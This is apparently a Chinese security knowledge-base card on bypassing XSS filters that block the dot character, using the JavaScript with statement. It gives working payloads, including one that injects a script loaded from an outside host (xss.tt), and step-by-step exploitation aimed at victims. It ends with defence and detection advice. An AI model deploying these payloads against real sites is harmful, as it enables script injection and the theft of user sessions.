---
id: web-generic-xss-with-statement-dot-filter-bypass
title: XSS 过滤点号 . 的绕过：with(location)with(hash) 以属性名代替 location.hash，eval(alert(1)) 执行；with + 节点名对象动态插 script
type: scenario
domain: web
path: web/generic/xss
technique: with-statement-dot-filter-bypass-xss
tags:
- web
- xss
- with
- filter-bypass
- dot
- dom
cve: []
severity: low
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1330
  verified_at: '2026-12-16T19:45:23+08:00'
  notes: 已对照原文全文核对：with(location)with(hash)eval(alert(1)) 绕点号过滤的 payload、with 作用域链原理、以及 DOM 变体 <svg/onload="[1].find(function(){with(`docom'|e|'nt`);;body.appendChild(createElement('script')).src='http://xss.tt/XA'})"> 均与原文一致。原文无本地图片。无 sources/source_url，domain 与 path 首段一致，未含赛事名；无版本声明。
url: /docs/web/generic/xss/web-generic-xss-with-statement-dot-filter-bypass/
draft: false
kb_aliases:
- with 绕过点号
- with(location)with(hash)
- 过滤点号 XSS
- with 语句 XSS
- 无点号 location.hash 访问
---

## 一句话结论

过滤规则拦截点号 `.` 时，可用 `with` 语句把对象加入作用域链，以属性名直接访问成员而不用点号：`<svg/onload=with(location)with(hash)eval(alert(1))>`——`with(location)` 后 `hash` 即 `location.hash`；原文还给出 `with` 配合节点名对象调用、动态创建并插入外链 `<script>` 的 DOM 变体。

## 原理

- **`with(obj)` 的作用域链**：把 `obj` 放到作用域链前端，块内未声明的标识符先在 `obj` 的属性里查找。于是 `with(location) { hash }` 等价 `location.hash`，`with(location)with(hash) ...` 可继续在 `location.hash`（字符串包装对象）上取属性/方法，全程不写 `.`。
- **载荷结构**：`<svg/onload=with(location)with(hash)eval(alert(1))>`——`onload` 触发后进入 `with(location)`，`hash` 命中 `location.hash`；再 `with(hash)`；`eval(alert(1))` 里 `alert(1)` 直接执行（原文思路：点号被拦时用 with 代替）。
- **“通过节点名称的对象调用”**：原文称 `with` 可实现通过节点名称的对象调用，并给出基于 DOM 方法创建/插入节点、把外部 JS 注入网页的 with 变体：`<svg/onload="[1].find(function(){with(\`docom'|e|'nt\`);;body.appendChild(createElement('script')).src='http://xss.tt/XA'})">`（原文写法；`with(...)` 承接对象名，`body`、`createElement`、`appendChild` 等以属性名/全局名直接调用）。
- **为什么可行**：`with` 是 JS 语句，属性名与全局对象方法名不需要点号语法；黑名单只匹配 `.` 或 `location.hash` 字面量时，with 形式可以等价访问。配合 `[1].find(fn)` 等无管理原语（不用 if/for 括号）还能绕关键词。

## 触发条件

- 注入点可执行内联事件/JS（示例 `<svg/onload=...>`）。
- 过滤器拦截 `.`（点号）或 `location.hash` 等带点字面量，但未拦 `with`、`hash`、`eval`、`alert`。
- 无 CSP 禁止内联事件。
- 变体的 DOM 插入方式需页面允许外链脚本（无严格 CSP）。

## 利用步骤

1. 找可注入 HTML 事件属性的点，确认点号 `.` 被过滤而 `with` 未被过滤。
2. 注入 `<svg/onload=with(location)with(hash)eval(alert(1))>`，访问页面看是否弹窗。
3. 若需加载外链 JS：用原文 DOM 变体，`[1].find(function(){with(...)...body.appendChild(createElement('script')).src='http://xss.tt/XA'})`，在攻击者站托管 JS。
4. 需要更隐蔽时配合其他无点号技巧（方括号属性访问、模板字面量等）。
5. 发给受害者/提交到存储点，等 onload 触发。

## PoC

```html
<svg/onload=with(location)with(hash)eval(alert(1))>
<svg/onload="[1].find(function(){with(`docom'|e|'nt`);;body.appendChild(createElement('script')).src='http://xss.tt/XA'})">
```

说明：第一条 `with(location)` 后 `hash` 即 `location.hash`；`eval(alert(1))` 中 `alert(1)` 直接求值执行。第二条为原文的 DOM 外链变体（`docom'|e|'nt` 按原文写法，实际过滤场景按原文）。

## 变体与关联

- 关联：[[web-generic-xss-with-scope-escalation-global-location]]（with 作用域链的另一种利用：块内给不存在属性赋值落到全局，改写 `location` 触发 `javascript:` URI）。
- 关联：[[web-generic-xss-js-global-object-bracket-property-comment-concat-bypass]]（用 `self/window/top` 方括号属性访问 + 注释拼接替代 `document.cookie` 点号写法）。
- 关联：[[web-generic-xss-tagged-template-blacklist-bypass]]（极端字符黑名单的标签模板替代圆括号/点号）。
- 关联：[[web-generic-xss-location-hash-tail-eval-executor-payload]]（同文 location.hash 尾部执行器载荷集合）。
- 变体：其它不用点号的访问方式——方括号 `location['hash']`、解构、模板字符串标签调用、`with(window)` 取全局。
- 变体：`with` + `constructor`/`__proto__` 等属性链（参考 with-scope-escalation 卡）。

## 检测与防御

- 输出编码/HTML 净化（白名单）替代字符黑名单；`with`、方括号、模板字面量、注释等都能变形，黑名单难穷举。
- CSP 禁 `unsafe-inline`，禁用内联事件处理器。
- 如必须过滤，应将 `with`、`eval`、`location`、`hash`、`constructor`、`createElement` 等同时纳入并做语法级检查。
- 监控：页面 HTML 中出现 `with(`、`on\w+=` 内联事件、外链 script 动态插入等。
